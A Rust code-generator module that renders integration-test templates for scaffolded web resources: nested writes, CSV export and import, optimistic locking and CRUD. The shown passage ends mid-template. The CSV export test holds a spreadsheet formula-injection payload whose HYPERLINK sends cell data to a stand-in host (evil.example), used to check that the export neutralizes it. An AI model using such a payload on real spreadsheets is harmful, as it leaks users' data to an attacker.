//! Render the generated write-path, CSV, lock, trash and authorization tests.

use crate::generate::dsl::Field;

/// Render the nested parent/child write-path test (issue #1323 AC7), appended to
/// `tests/<snake>.rs` for a `--belongs-to` scaffold.
///
/// Pins the three claims the nesting makes, in one in-process `#[tokio::test]`:
///
/// * creating a child under a parent redirects (303 PRG) to that parent's show
///   route — the same contract the generated `nested_create` handler has;
/// * the child then appears in **that** parent's list;
/// * and it does **not** appear under a different parent — the negative half,
///   which is what makes the parent-scoping assertion have teeth.
///
/// Plus the security claim the nested create rests on: a body-supplied foreign
/// key is ignored, because the handler overwrites it from the path before
/// validating.
///
/// Like every other generated write-path test this drives a stand-in resource
/// rather than the project's own handlers (a `tests/*.rs` integration binary
/// cannot import a binary crate's modules) and needs no database, so it is a
/// visible green rather than an `#[ignore]`d one.
#[allow(
    clippy::too_many_lines,
    reason = "a single verbatim test template plus its placeholder substitutions"
)]
pub(super) fn render_nested_write_path_smoke_test(
    pascal_name: &str,
    plural: &str,
    nesting: &crate::generate::nested::Nesting,
) -> String {
    const TEMPLATE: &str = r#"
// ── nested parent/child write path (issue #1323) ──────────────────────────
//
// create child under parent -> child appears in THAT parent's list -> child
// does NOT appear under a different parent. `TestApp::new()` disables CSRF, so
// these same-origin form POSTs need no `_csrf` token (the real
// form_for-rendered inline form injects one for the browser).
#[tokio::test]
async fn __PLURAL___nested_under_parent() {
    use autumn_web::test::{TestApp, TestClient};

    // A process-local stand-in for the persistence layer: `(id, parent_id, name)`
    // rows shared across requests within this test. No database required.
    static NESTED_STORE: std::sync::Mutex<Vec<(i64, i64, String)>> =
        std::sync::Mutex::new(Vec::new());

    #[derive(serde::Deserialize, serde::Serialize, Default, validator::Validate, Clone)]
    struct NestedForm {
        #[validate(length(min = 1, message = "must not be blank"))]
        name: String,
        // Mirrors the generated `__PASCAL__Form`: the parent foreign key carries
        // `#[serde(default)]` because the nested inline form renders no control
        // for it, so a nested submission legitimately omits it.
        #[serde(default)]
        __FK__: String,
    }

    #[get("/__PARENT_PLURAL__/{__FK__}/__PLURAL__")]
    async fn nested_index(__FK__: Path<i64>) -> Markup {
        let store = NESTED_STORE.lock().unwrap();
        html! {
            h1 { "__PLURAL__ for __PARENT_PLURAL__ " (*__FK__) }
            ul {
                @for (_, parent, name) in store.iter() {
                    @if *parent == *__FK__ { li { (name.as_str()) } }
                }
            }
        }
    }

    #[post("/__PARENT_PLURAL__/{__FK__}/__PLURAL__")]
    async fn nested_create(__FK__: Path<i64>, form: ChangesetForm<NestedForm>) -> impl IntoResponse {
        match form.into_valid() {
            Ok(mut valid) => {
                // The parent is the ROUTE, never the payload -- exactly what the
                // generated handler does before it validates and inserts.
                valid.__FK__ = __FK__.to_string();
                let parent: i64 = valid.__FK__.parse().unwrap_or_default();
                let mut store = NESTED_STORE.lock().unwrap();
                let id = store.iter().map(|(i, _, _)| *i).max().unwrap_or(0) + 1;
                store.push((id, parent, valid.name));
                Redirect::to(&format!("/__PARENT_PLURAL__/{}", *__FK__)).into_response()
            }
            Err(form) => (
                StatusCode::UNPROCESSABLE_ENTITY,
                html! { (autumn_web::form::text_input(&form.changeset, "name", "name")) },
            )
                .into_response(),
        }
    }

    let client: TestClient = TestApp::new()
        .routes(routes![nested_index, nested_create])
        .build();

    // Create a child under parent 1: PRG redirects (303 See Other) to that
    // parent's show page, not to the child's own index.
    client
        .post("/__PARENT_PLURAL__/1/__PLURAL__")
        .form("name=under-parent-one")
        .send()
        .await
        .assert_status(303)
        .assert_header("location", "/__PARENT_PLURAL__/1");

    // It shows up in THAT parent's list ...
    client
        .get("/__PARENT_PLURAL__/1/__PLURAL__")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("under-parent-one");

    // ... and NOT under a different parent. This negative is the whole point of
    // the nested read route: a list scoped to one parent must never leak
    // another's rows.
    let other_parent = client.get("/__PARENT_PLURAL__/2/__PLURAL__").send().await;
    other_parent.assert_ok();
    assert!(
        !other_parent.text().contains("under-parent-one"),
        "a child must not appear under a different parent:\n{}",
        other_parent.text()
    );

    // A hand-crafted body carrying its own foreign key cannot re-parent the
    // child: the path wins, because the handler overwrites the field before it
    // validates.
    client
        .post("/__PARENT_PLURAL__/2/__PLURAL__")
        .form("name=path-wins&__FK__=1")
        .send()
        .await
        .assert_status(303);
    let parent_one = client.get("/__PARENT_PLURAL__/1/__PLURAL__").send().await;
    assert!(
        !parent_one.text().contains("path-wins"),
        "a submitted __FK__ must not override the parent in the URL:\n{}",
        parent_one.text()
    );
    client
        .get("/__PARENT_PLURAL__/2/__PLURAL__")
        .send()
        .await
        .assert_body_contains("path-wins");

    // An invalid submission re-renders at 422 with an inline error and persists
    // nothing -- the parent's list is unchanged.
    client
        .post("/__PARENT_PLURAL__/1/__PLURAL__")
        .form("name=")
        .send()
        .await
        .assert_status(422)
        .assert_body_contains("role=\"alert\"");
    let after = client.get("/__PARENT_PLURAL__/1/__PLURAL__").send().await;
    assert!(
        after.text().matches("<li>").count() == 1,
        "a rejected create must not persist a row:\n{}",
        after.text()
    );
}
"#;
    TEMPLATE
        .replace("__PARENT_PLURAL__", &nesting.parent_plural)
        .replace("__PASCAL__", pascal_name)
        .replace("__FK__", &nesting.fk)
        .replace("__PLURAL__", plural)
}

/// Render the generated `tests/<snake>.rs` CSV-download test (issue #1315, AC6).
///
/// Like [`render_write_path_smoke_test`] this drives a stand-in resource rather
/// than the real `routes::{plural}::export_csv` — a `tests/` binary cannot
/// import a project's own code when the project has no `src/lib.rs`, so the
/// stand-in restates the model's column list and the two cell expressions the
/// generated impl uses (`unwrap_or_default()` for a NULL, `csv_text_cell` for
/// text).
///
/// What it proves is the DOWNLOAD CONTRACT end to end on the real shipped
/// primitives: `export_csv` writing RFC 4180, `Download` deriving
/// `Content-Type`/`Content-Disposition`/`Content-Length` from the `.csv`
/// filename, the formula guard surviving into the body, and the whole
/// in-process request pipeline. It does NOT pin `src/routes/{plural}.rs`'s
/// `csv_columns` — nothing in a `tests/` binary can see that impl; the
/// generator-side tests (`csv_columns_cover_every_scaffolded_column_in_
/// declaration_order`, `csv_value_expr_never_stringifies_an_option_as_none`)
/// own that.
///
/// Needs no database, so it is NOT `#[ignore]`d — it runs on a bare `cargo test`.
#[allow(clippy::too_many_lines)] // the emitted test body is one raw-string template
pub(super) fn render_csv_export_smoke_test(plural: &str, fields: &[Field]) -> String {
    use std::fmt::Write as _;
    // `id` plus the model's columns, in the generated `CsvSchema::csv_columns` order.
    let mut columns = String::from("\"id\"");
    let mut header_row = String::from("id");
    // `created_at` closes the list, matching `render_csv_schema_impl`.
    let names: Vec<&str> = fields
        .iter()
        .map(|f| f.name.as_str())
        .chain(std::iter::once("created_at"))
        .collect();
    for name in &names {
        let _ = write!(columns, ", \"{name}\"");
        let _ = write!(header_row, ",{name}");
    }
    // Three rows, one rule each. Cells are `Option<String>` so a NULL column is a real `None`:
    // a debug format in place of `unwrap_or_default()` would print `None` and fail the test.
    // Rows 2 and 3 set only the first cell.
    let cells = |first: &str| -> String {
        let mut out = String::new();
        for (i, _) in names.iter().enumerate() {
            if i > 0 {
                out.push_str(", ");
            }
            if i == 0 {
                out.push_str(first);
            } else {
                out.push_str("None");
            }
        }
        out
    };
    let filled_cells = names
        .iter()
        .map(|name| format!("Some(\"{name}-value\".to_owned())"))
        .collect::<Vec<_>>()
        .join(", ");
    // `a,b "q"` + a newline: every character RFC 4180 has a rule for.
    let quoting_cells = cells("Some(\"a,b \\\"q\\\"\\nz\".to_owned())");
    // A formula-injection payload a spreadsheet would execute.
    let formula_cells = cells(
        "Some(\"=HYPERLINK(\\\"https://evil.example/?d=\\\"&A2,\\\"quarterly report\\\")\".to_owned())",
    );
    format!(
        "\n\
         // ── CSV export download (issue #1315) ─────────────────────────────────────\n\
         //\n\
         // Drives the same `export_csv` + `Download` pair the generated\n\
         // `GET /{plural}/export.csv` handler uses. Proves the download contract\n\
         // (200, `text/csv`, an `attachment` disposition, the header row) and the\n\
         // three cell rules the export depends on: a NULL column is an EMPTY cell,\n\
         // a value containing a comma/quote/newline is RFC 4180 quoted, and a value\n\
         // that looks like a spreadsheet formula is neutralized.\n\
         //\n\
         // The row type is a stand-in -- a `tests/` binary cannot import this\n\
         // project's own modules (see `docs/guide/tutorial/11-testing.md`) -- so it\n\
         // restates the column list and the two cell expressions from\n\
         // `src/routes/{plural}.rs`. Keep them in step if you edit that impl.\n\
         //\n\
         // No database required, so this runs on a plain `cargo test`.\n\
         #[tokio::test]\n\
         async fn {plural}_export_csv_downloads_a_spreadsheet() {{\n    \
         use autumn_web::test::{{TestApp, TestClient}};\n\n    \
         /// Mirror of `src/routes/{plural}.rs`'s `csv_text_cell`.\n    \
         fn csv_text_cell(value: String) -> String {{\n        \
         if value.starts_with(['=', '+', '-', '@', '\\t', '\\r']) {{\n            \
         let mut guarded = String::with_capacity(value.len() + 1);\n            \
         guarded.push('\\'');\n            \
         guarded.push_str(&value);\n            \
         guarded\n        \
         }} else {{\n            \
         value\n        \
         }}\n    \
         }}\n\n    \
         /// Stand-in for the scaffolded model: `id` plus one cell per column, in\n    \
         /// the order `src/routes/{plural}.rs`'s `CsvSchema` impl lists them.\n    \
         /// `None` is a NULL column.\n    \
         struct ExportRow {{\n        \
         id: i64,\n        \
         cells: Vec<Option<String>>,\n    \
         }}\n\n    \
         impl autumn_web::data::csv::CsvSchema for ExportRow {{\n        \
         fn csv_columns() -> &'static [&'static str] {{\n            \
         &[{columns}]\n        \
         }}\n\n        \
         fn to_csv_record(&self) -> Vec<String> {{\n            \
         let mut record = vec![self.id.to_string()];\n            \
         record.extend(\n                \
         self.cells\n                    \
         .iter()\n                    \
         .map(|cell| csv_text_cell(cell.clone().unwrap_or_default())),\n            \
         );\n            \
         record\n        \
         }}\n    \
         }}\n\n    \
         #[get(\"/{plural}/export.csv\")]\n    \
         async fn export_csv() -> AutumnResult<autumn_web::download::Download> {{\n        \
         let rows = vec![\n            \
         ExportRow {{ id: 1, cells: vec![{filled_cells}] }},\n            \
         ExportRow {{ id: 2, cells: vec![{quoting_cells}] }},\n            \
         ExportRow {{ id: 3, cells: vec![{formula_cells}] }},\n        \
         ];\n        \
         let mut body: Vec<u8> = Vec::new();\n        \
         autumn_web::data::csv::export_csv(rows, &mut body)?;\n        \
         Ok(autumn_web::download::Download::from_bytes(body).filename(\"{plural}.csv\"))\n    \
         }}\n\n    \
         let client: TestClient = TestApp::new().routes(routes![export_csv]).build();\n    \
         let response = client.get(\"/{plural}/export.csv\").send().await;\n    \
         response\n        \
         .assert_ok()\n        \
         .assert_header_contains(\"content-type\", \"text/csv\")\n        \
         .assert_header_contains(\"content-disposition\", \"attachment\")\n        \
         .assert_header_contains(\"content-disposition\", \"filename=\\\"{plural}.csv\\\"\")\n        \
         // The header row is the model's columns, in `csv_columns` order.\n        \
         .assert_body_contains(\"{header_row}\");\n\n    \
         let body = response.text();\n    \
         // Rows 2 and 3 carry NULL cells: those are EMPTY, never the literal\n    \
         // `None` a debug format would print.\n    \
         assert!(\n        \
         !body.contains(\"None\"),\n        \
         \"a NULL column must export as an empty cell, not `None`:\\n{{body}}\"\n    \
         );\n    \
         // RFC 4180: an embedded double quote is doubled and the whole field is\n    \
         // quoted, so a comma or newline inside it never splits the row.\n    \
         assert!(\n        \
         body.contains(\"\\\"\\\"q\\\"\\\"\"),\n        \
         \"a value containing a quote must be RFC 4180 escaped:\\n{{body}}\"\n    \
         );\n    \
         // A leading `=` is neutralized, so a spreadsheet shows the text instead\n    \
         // of executing it against the rest of the sheet.\n    \
         assert!(\n        \
         body.contains(\"'=HYPERLINK\"),\n        \
         \"a formula-looking value must be prefixed so the sheet treats it as text:\\n{{body}}\"\n    \
         );\n\
         }}\n"
    )
}

/// Render the CSV import test (issue #1393, AC6) appended to
/// `tests/<snake>.rs`.
///
/// Emitted under exactly the gate that decides whether the import routes exist
/// at all, alongside the export's download test.
///
/// Like every #1127-style generated test this drives a STAND-IN resource rather
/// than the app's own handler — a `tests/*.rs` integration binary cannot import
/// a binary crate's modules (see `docs/guide/tutorial/11-testing.md`) — but it
/// drives the REAL shipped primitives the generated handler is built on: the
/// `Multipart` extractor, `import_csv`, `ImportMode::DryRun`, and the
/// `ImportReport` the preview is rendered from. It needs no database (a
/// process-local store stands in for the persistence layer), so it is a visible
/// green rather than an `#[ignore]`d test, and its assertions have real failure
/// power: a handler that wrote on a dry run, lost the bad row's line number, or
/// silently dropped the valid one turns it red.
#[allow(
    clippy::too_many_lines,
    reason = "the body is one emitted test template — splitting it would break \
              the generated file into fragments no reader wants to reassemble"
)]
pub(super) fn render_csv_import_smoke_test(plural: &str) -> String {
    const TEMPLATE: &str = r#"

// ── CSV import: dry-run preview, then commit (issue #1393) ─────────────────
//
// The two halves of the import contract, driven through the same primitives
// `POST /__PLURAL__/import` uses:
//
//   * a submit that does NOT confirm runs `ImportMode::DryRun`, reports one
//     insertable row and one row error carrying the bad row's LINE NUMBER, and
//     writes nothing;
//   * a submit that confirms writes exactly the valid row.
//
// The uploaded file is two data rows, one valid and one not, so "1 good, 1 bad"
// is proven rather than assumed. The resource here is a stand-in (a `tests/`
// binary cannot import this project's own modules — see
// `docs/guide/tutorial/11-testing.md`) with one deliberately simple validation
// rule; the real handler runs the model's own `#[validate(...)]` rules through
// the same `Changeset` a form submission goes through.
//
// No database required, so this runs on a plain `cargo test`.
//
// CSRF: `TestApp::new()` disables CSRF (like Spring Security's test support),
// so this multipart POST carries no `_csrf` token. The real, generated upload
// form renders the CSRF and submit-token hidden inputs as its FIRST fields for
// the browser; the in-process harness does not require them, and this note
// records that the absent token is intentional.
#[tokio::test]
async fn __PLURAL___csv_import_previews_then_commits() {
    use autumn_web::data::csv::{ImportMode, ImportOptions, ImportRowResult, import_csv};
    use autumn_web::test::{TestApp, TestClient};
    use std::sync::{Mutex, OnceLock};

    /// Stands in for the persistence layer: the titles that were really written.
    fn store() -> &'static Mutex<Vec<String>> {
        static STORE: OnceLock<Mutex<Vec<String>>> = OnceLock::new();
        STORE.get_or_init(|| Mutex::new(Vec::new()))
    }

    /// A `multipart/form-data` body (boundary `BOUND`) with the CSV file part
    /// and, optionally, the `commit` confirmation. `None` models an UNCHECKED
    /// checkbox, which submits no part at all — that absence is what keeps a
    /// dry run the default.
    fn probe_body(csv: &str, commit: Option<&str>) -> String {
        let mut out = String::new();
        out.push_str("--BOUND\r\n");
        out.push_str("Content-Disposition: form-data; name=\"file\"; filename=\"rows.csv\"\r\n");
        out.push_str("Content-Type: text/csv\r\n\r\n");
        out.push_str(csv);
        out.push_str("\r\n");
        if let Some(commit) = commit {
            out.push_str("--BOUND\r\n");
            out.push_str("Content-Disposition: form-data; name=\"commit\"\r\n\r\n");
            out.push_str(commit);
            out.push_str("\r\n");
        }
        out.push_str("--BOUND--\r\n");
        out
    }

    #[post("/__PLURAL__/import-probe")]
    async fn import_probe(
        mut multipart: autumn_web::extract::Multipart,
    ) -> AutumnResult<String> {
        let mut uploaded: Vec<u8> = Vec::new();
        let mut commit = false;
        while let Some(field) = multipart.next_field().await? {
            // `name()` borrows the field, which the consuming read below moves.
            let field_name = field.name().map(str::to_owned);
            match field_name.as_deref() {
                Some("file") => uploaded = field.bytes_limited().await?,
                Some("commit") => {
                    let value =
                        String::from_utf8(field.bytes_limited().await?).unwrap_or_default();
                    commit = matches!(value.trim(), "1" | "on" | "true" | "yes");
                }
                _ => {}
            }
        }
        let options = ImportOptions {
            mode: if commit {
                ImportMode::Insert
            } else {
                ImportMode::DryRun
            },
            ..ImportOptions::default()
        };
        // Collected during the parse pass and written afterwards, because
        // `import_csv`'s handler is a synchronous closure that cannot await a
        // write — the same reason the generated handler defers to
        // `save_many_skip_invalid` after the pass rather than writing per row.
        let mut pending: Vec<String> = Vec::new();
        let report = import_csv(&uploaded[..], &options, |_line, row, _mode| {
            let title = row
                .get("title")
                .map(String::as_str)
                .unwrap_or_default()
                .trim()
                .to_owned();
            if title.is_empty() {
                return ImportRowResult::FieldError {
                    column: "title".to_owned(),
                    message: "must not be blank".to_owned(),
                };
            }
            if commit {
                pending.push(title);
            }
            ImportRowResult::Inserted
        });
        if commit {
            store().lock().expect("import store").extend(pending);
        }
        Ok(format!(
            "read {} / would insert {} / errors {} / first error line {}",
            report.total_rows(),
            report.inserted,
            report.errors.len(),
            // `iter().next()`, not `first()`: this test imports
            // `diesel::prelude::*`, whose `RunQueryDsl::first` also applies here.
            report.errors.iter().next().map_or(0, |error| error.line),
        ))
    }

    /// What actually got written, so the assertions below are about persisted
    /// rows rather than about the handler's own report of itself.
    #[get("/__PLURAL__/import-probe/written")]
    async fn written() -> String {
        store().lock().expect("import store").join(",")
    }

    let client: TestClient = TestApp::new()
        .routes(routes![import_probe, written])
        .build();

    // Line 1 is the header, line 2 is valid, line 3 has a blank `title`.
    let csv = "title,note\r\nKeep me,fine\r\n,blank title\r\n";

    // ── the dry run ────────────────────────────────────────────────────────
    let preview = client
        .post("/__PLURAL__/import-probe")
        .header("content-type", "multipart/form-data; boundary=BOUND")
        .body(probe_body(csv, None))
        .send()
        .await;
    preview
        .assert_ok()
        .assert_body_contains("read 2")
        .assert_body_contains("would insert 1")
        .assert_body_contains("errors 1")
        // The line number is what makes the report actionable: the operator has
        // to be able to find the bad row in the file they uploaded.
        .assert_body_contains("first error line 3");

    let after_preview = client
        .get("/__PLURAL__/import-probe/written")
        .send()
        .await
        .text();
    assert!(
        after_preview.is_empty(),
        "a dry run must not write: store held {after_preview:?}"
    );

    // ── the confirmed commit ───────────────────────────────────────────────
    client
        .post("/__PLURAL__/import-probe")
        .header("content-type", "multipart/form-data; boundary=BOUND")
        .body(probe_body(csv, Some("1")))
        .send()
        .await
        .assert_ok()
        .assert_body_contains("would insert 1")
        .assert_body_contains("errors 1");

    let after_commit = client
        .get("/__PLURAL__/import-probe/written")
        .send()
        .await
        .text();
    assert_eq!(
        after_commit, "Keep me",
        "exactly the valid row must persist, and the invalid one must not"
    );
}
"#;
    TEMPLATE.replace("__PLURAL__", plural)
}

/// Render the write-path portion of `tests/<snake>.rs` (issue #1127): one
/// in-process `#[tokio::test]` that exercises the full mutating surface —
/// create (happy path), update, delete, AND the validation-failure re-render —
/// through `autumn_web::test::{TestApp, TestClient}`.
///
/// Like the read index smoke test, this redeclares a *stand-in* CRUD resource
/// rather than importing the project's own handlers (a `tests/*.rs` integration
/// binary can't import a binary crate's modules — see
/// `docs/guide/tutorial/11-testing.md`). It proves the write-path *request
/// mechanism* on the real, shipped primitives the generated handlers are built
/// on — the `ChangesetForm`/`Changeset` round-trip (issue #1124), the typed
/// `text_input` renderer, and `Redirect` — independent of the specific model's
/// columns (already exercised by the other generated smoke tests). Its redirect
/// contract mirrors the generated handlers exactly: those now redirect with
/// `Redirect::to(...)` (a real 303 See Other with a `Location` header), the same
/// primitive `docs/guide/path-helpers.md` recommends over a meta-refresh page —
/// create/delete to the index route, update to the show route:
///
/// * a valid `POST` redirects (303 See Other) to the index route and the row is
///   observable on a follow-up read (create);
/// * a `POST` to the `/{id}/update` route redirects (303) to the show route and
///   the change is observable on a follow-up read (update);
/// * a `POST` to the generated `/{id}/delete` HTML action (issue #1021)
///   redirects (303) and the row is gone on the next read (delete);
/// * an invalid `POST` re-renders the form at 422 with the submitted input
///   preserved and an inline `role="alert"` error — it does NOT redirect and
///   does NOT persist (validation failure, issue #1124).
///
/// It needs no database: a process-local in-memory store stands in for the
/// persistence layer, so the whole write-path suite runs in-process with zero
/// external services and is a visible green (never `#[ignore]`d) — the row-count
/// assertions on each read give it real failure power, so a broken handler (a
/// 200 instead of a redirect, a no-op delete, a create that skips validation)
/// turns it red.
///
/// CSRF: `TestApp::new()` disables CSRF (like Spring Security's test support),
/// so these same-origin form `POST`s carry no `_csrf` token. The real,
/// `form_for`-rendered forms (PR #1587) auto-inject a hidden CSRF field for the
/// browser; the in-process harness does not require it, and this comment
/// records that so the absent token reads as intentional, not a gap.
/// Render the optimistic-locking stale-write test (issue #1318, AC6).
///
/// Emitted only for a scaffold whose model declares `lock_version`, alongside
/// [`render_write_path_smoke_test`] and in the same in-process style: a
/// process-local store stands in for the persistence layer, so it runs with no
/// database and is a visible green rather than an `#[ignore]`d one.
///
/// The stand-in `update` mirrors the generated handler's contract — a
/// compare-and-swap on the submitted version, a 409 re-render carrying the
/// author's own input plus the row's CURRENT version, and a version bump only on
/// the winning write:
///
/// * a submit carrying a stale version responds 409, re-renders the author's
///   input, and leaves the stored row EXACTLY as the other writer left it;
/// * a submit carrying the current version redirects (303) and bumps the
///   version, so the next stale submit is rejected against the new value.
///
/// The 409 body hands back the fresh version deliberately: re-rendering the
/// stale one would make the form permanently unsavable, since every resubmit
/// would lose the same race again.
///
/// SCOPE, stated plainly: like every #1127-style generated test this exercises
/// the *request mechanism* against a stand-in, not the app's own handler (a
/// `tests/*.rs` binary cannot import a binary crate's modules). It pins the
/// contract a reader can then hold the handler to; it does NOT fail if the
/// emitted `WHERE lock_version = ...` guard is removed. Two other tests cover
/// that: `lock_version_update_guards_the_write_and_bumps_the_version` in the
/// generator's own suite asserts the emitted statement, and
/// `crates/autumn-cli/tests/integration/generate_lock_version_postgres.rs` runs the
/// generated migration and statement against real Postgres — including two
/// concurrent transactions — to prove the semantics.
pub(super) fn render_optimistic_lock_smoke_test(plural: &str) -> String {
    const TEMPLATE: &str = r#"

// -- optimistic locking: stale write is rejected (issue #1318) --------------
//
// Two authors open the same row; the second one to save must not silently
// clobber the first. Exercises the generated update handler's contract against
// a stand-in resource: compare-and-swap on the submitted `lock_version`, a 409
// re-render (never a redirect, never a dead-end error page) when it is stale,
// and a version bump only on the write that wins.
#[tokio::test]
async fn __PLURAL___optimistic_lock_conflict() {
    use autumn_web::test::{TestApp, TestClient};

    // `(id, name, lock_version)` — the process-local stand-in for the row.
    static ROW: std::sync::Mutex<(i64, String, i32)> =
        std::sync::Mutex::new((1, String::new(), 0));

    #[get("/__PLURAL__/{id}")]
    async fn show(id: Path<i64>) -> Markup {
        let _ = id;
        let row = ROW.lock().unwrap();
        html! { p { "name=" (row.1.as_str()) " lock_version=" (row.2) } }
    }

    #[post("/__PLURAL__/{id}/update")]
    async fn update(id: Path<i64>, body: autumn_web::reexports::axum::body::Bytes) -> impl IntoResponse {
        let expected: i32 = url::form_urlencoded::parse(body.as_ref())
            .find(|(key, _)| key == "lock_version")
            .and_then(|(_, value)| value.parse().ok())
            .unwrap_or(-1);
        let submitted: String = url::form_urlencoded::parse(body.as_ref())
            .find(|(key, _)| key == "name")
            .map(|(_, value)| value.into_owned())
            .unwrap_or_default();

        let mut row = ROW.lock().unwrap();
        // Compare-and-swap, exactly like the generated
        // `WHERE lock_version = $expected ... SET lock_version = lock_version + 1`.
        if row.2 != expected {
            // Stale: re-render the author's own input with the CURRENT version,
            // so a second Save applies their edit on top of the newer row.
            return (
                StatusCode::CONFLICT,
                html! {
                    p role="alert" { "This record was changed by someone else since you opened it." }
                    input type="hidden" name="lock_version" value=(row.2);
                    input type="text" name="name" value=(submitted.as_str());
                },
            )
                .into_response();
        }
        row.1 = submitted;
        row.2 += 1;
        Redirect::to(&format!("/__PLURAL__/{}", *id)).into_response()
    }

    let client: TestClient = TestApp::new().routes(routes![show, update]).build();

    // Both authors opened the row at version 0. The first save wins: 303 to the
    // show page, and the version is bumped to 1.
    client
        .post("/__PLURAL__/1/update")
        .form("name=first-author&lock_version=0")
        .send()
        .await
        .assert_status(303)
        .assert_header("location", "/__PLURAL__/1");
    client
        .get("/__PLURAL__/1")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("name=first-author")
        .assert_body_contains("lock_version=1");

    // The second author still holds version 0. Their save is rejected with a
    // 409 re-render that keeps what they typed and carries the row's CURRENT
    // version, so the next Save can succeed instead of losing forever.
    client
        .post("/__PLURAL__/1/update")
        .form("name=second-author&lock_version=0")
        .send()
        .await
        .assert_status(409)
        .assert_body_contains("changed by someone else")
        .assert_body_contains("second-author")
        .assert_body_contains("value=\"1\"");

    // The stale submit changed nothing: the first author's value and the
    // version they produced both stand.
    client
        .get("/__PLURAL__/1")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("name=first-author")
        .assert_body_contains("lock_version=1");

    // Re-submitting against the version the 409 handed back succeeds and bumps
    // again — the conflict is recoverable, not a dead end.
    client
        .post("/__PLURAL__/1/update")
        .form("name=second-author&lock_version=1")
        .send()
        .await
        .assert_status(303);
    client
        .get("/__PLURAL__/1")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("name=second-author")
        .assert_body_contains("lock_version=2");
}
"#;
    TEMPLATE.replace("__PLURAL__", plural)
}

#[allow(clippy::too_many_lines)] // the emitted test body is one raw-string template
pub(super) fn render_write_path_smoke_test(
    pascal_name: &str,
    plural: &str,
    bulk_delete: bool,
) -> String {
    const TEMPLATE: &str = r#"
// ── write-path CRUD (issue #1127) ─────────────────────────────────────────
//
// Exercises create / update / delete and the validation-failure re-render in
// one in-process test against a stand-in resource. `TestApp::new()` disables
// CSRF, so these same-origin form POSTs need no `_csrf` token (the real
// form_for-rendered forms inject one for the browser; PR #1587).
#[tokio::test]
async fn __PLURAL___write_path_crud() {
    use autumn_web::test::{TestApp, TestClient};

    // A process-local, in-memory stand-in for the persistence layer: `(id, name)`
    // rows shared across requests within this test. No database required.
    static STORE: std::sync::Mutex<Vec<(i64, String)>> = std::sync::Mutex::new(Vec::new());

    #[derive(serde::Deserialize, serde::Serialize, Default, validator::Validate, Clone)]
    struct Form {
        #[validate(length(min = 1, message = "must not be blank"))]
        name: String,
        witness: String,
    }

    #[get("/__PLURAL__")]
    async fn index() -> Markup {
        let store = STORE.lock().unwrap();
        let count = store.len() as i64;
        html! {
            h1 { "__PLURAL__" }
            p { (count) " row(s)" }
            ul { @for (_, name) in store.iter() { li { (name.as_str()) } } }
        }
    }

    #[post("/__PLURAL__")]
    async fn create(form: ChangesetForm<Form>) -> impl IntoResponse {
        match form.into_valid() {
            Ok(valid) => {
                let mut store = STORE.lock().unwrap();
                let id = store.iter().map(|(i, _)| *i).max().unwrap_or(0) + 1;
                store.push((id, valid.name));
                Redirect::to("/__PLURAL__").into_response()
            }
            Err(form) => (
                StatusCode::UNPROCESSABLE_ENTITY,
                html! {
                    (autumn_web::form::text_input(&form.changeset, "name", "name"))
                    (autumn_web::form::text_input(&form.changeset, "witness", "witness"))
                },
            )
                .into_response(),
        }
    }

    #[post("/__PLURAL__/{id}/update")]
    async fn update(id: Path<i64>, form: ChangesetForm<Form>) -> impl IntoResponse {
        let valid = match form.into_valid() {
            Ok(valid) => valid,
            Err(_) => return StatusCode::UNPROCESSABLE_ENTITY.into_response(),
        };
        {
            let mut store = STORE.lock().unwrap();
            if let Some(row) = store.iter_mut().find(|(i, _)| *i == *id) {
                row.1 = valid.name;
            }
        }
        // Mirror the generated handler: update redirects to the show route.
        Redirect::to(&format!("/__PLURAL__/{}", *id)).into_response()
    }

    #[post("/__PLURAL__/{id}/delete")]
    async fn destroy(id: Path<i64>) -> impl IntoResponse {
        STORE.lock().unwrap().retain(|(i, _)| *i != *id);
        Redirect::to("/__PLURAL__")
    }__BULK_HANDLER__

    let client: TestClient = TestApp::new()
        .routes(routes![index, create, update, destroy__BULK_ROUTE__])
        .build();

    // Create (happy path): a valid POST redirects (303 See Other) to the index
    // route and the row is persisted — a follow-up read shows it.
    client
        .post("/__PLURAL__")
        .form("name=first-record&witness=w")
        .send()
        .await
        .assert_status(303)
        .assert_header("location", "/__PLURAL__");
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("first-record")
        .assert_body_contains("1 row(s)");

    // Validation failure: an invalid create re-renders the form at 422 with the
    // submitted input preserved and an inline error — it does NOT redirect and
    // does NOT persist (the row count stays at 1).
    client
        .post("/__PLURAL__")
        .form("name=&witness=kept-on-error")
        .send()
        .await
        .assert_status(422)
        .assert_body_contains("kept-on-error")
        .assert_body_contains("role=\"alert\"");
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_body_contains("1 row(s)");

    // Update (happy path): a POST of changed fields redirects (303) to the show
    // route and the change is observable on a subsequent read. The row count is
    // unchanged, so the value was replaced in place, not appended.
    client
        .post("/__PLURAL__/1/update")
        .form("name=second-record&witness=w")
        .send()
        .await
        .assert_status(303)
        .assert_header("location", "/__PLURAL__/1");
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_body_contains("second-record")
        .assert_body_contains("1 row(s)");

    // Delete: the generated HTML delete action removes the row — a POST to the
    // `/delete` route redirects and the row is gone on the next index read.
    client
        .post("/__PLURAL__/1/delete")
        .send()
        .await
        .assert_status(303)
        .assert_header("location", "/__PLURAL__");
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_body_contains("0 row(s)");__BULK_STEPS__
}
"#;
    // #1312: bulk delete-selected stand-in. Repeated `ids`, 303 to the index, and an empty
    // selection is a no-op rather than a 400.
    const BULK_HANDLER: &str = r#"

    // Issue #1312: the index list's bulk form posts the checked rows here as
    // repeated `ids` pairs. They decode into a `Vec<i64>` (issue #3394). A
    // malformed body and an empty selection are each a no-op — a list-write
    // endpoint never 400s on bad params.
    #[derive(serde::Deserialize)]
    struct BulkSelection {
        #[serde(default, alias = "ids[]")]
        ids: Vec<i64>,
    }

    #[post("/__PLURAL__/bulk_delete")]
    async fn bulk_delete(
        body: autumn_web::reexports::axum::body::Bytes,
    ) -> impl IntoResponse {
        if let Ok(BulkSelection { ids }) = autumn_web::form::from_urlencoded(&body) {
            STORE.lock().unwrap().retain(|(i, _)| !ids.contains(i));
        }
        Redirect::to("/__PLURAL__")
    }"#;
    const BULK_STEPS: &str = r#"

    // Bulk delete (issue #1312): re-seed two rows, then submit both ids the way
